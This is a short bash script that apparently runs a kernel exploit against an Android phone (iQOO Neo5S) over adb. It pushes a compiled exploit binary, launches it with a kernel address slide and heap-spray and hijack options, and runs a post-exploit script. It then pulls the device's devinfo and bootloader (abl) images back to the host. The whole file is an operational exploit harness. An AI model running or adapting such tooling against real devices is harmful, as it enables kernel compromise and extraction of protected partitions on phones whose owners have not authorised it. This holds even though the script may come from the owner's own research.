#!/bin/bash
export MSYS_NO_PATHCONV=1
ADB="D:/Data/SDK/Android/platform-tools/adb.exe"
SLIDE="2e0ca00000"
WORK="D:/Data/Work/Project/IQOO-Neo5S/ghostlock"
cd "$WORK" || exit 1
echo "start $(date)"
for i in $(seq 1 80); do
  L=$("$ADB" shell cat /proc/loadavg 2>/dev/null | awk '{print int($1)}')
  echo "iter $i load1=$L"
  if [ -n "$L" ] && [ "$L" -lt 6 ]; then echo "LOAD OK"; break; fi
  sleep 5
done
"$ADB" push build/prbin /data/local/tmp/pr 2>&1
"$ADB" shell "chmod 755 /data/local/tmp/pr /data/local/tmp/read_devinfo.sh; rm -f /data/local/tmp/pr.log /data/local/tmp/gptinfo.txt /data/local/tmp/devinfo.bin /data/local/tmp/abl.img; date; /data/local/tmp/pr $SLIDE hammer hijack shape2 sen victim shell ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids post=/data/local/tmp/read_devinfo.sh"
echo "PR RC=$?"
"$ADB" wait-for-device
sleep 5
"$ADB" shell 'cat /proc/uptime; echo "---tail---"; tail -25 /data/local/tmp/pr.log; echo "---GPT---"; cat /data/local/tmp/gptinfo.txt' 2>&1
"$ADB" pull /data/local/tmp/devinfo.bin "$WORK/devinfo.bin" 2>&1 | tail -2
"$ADB" pull /data/local/tmp/abl.img "$WORK/abl.img" 2>&1 | tail -2
echo "done $(date)"
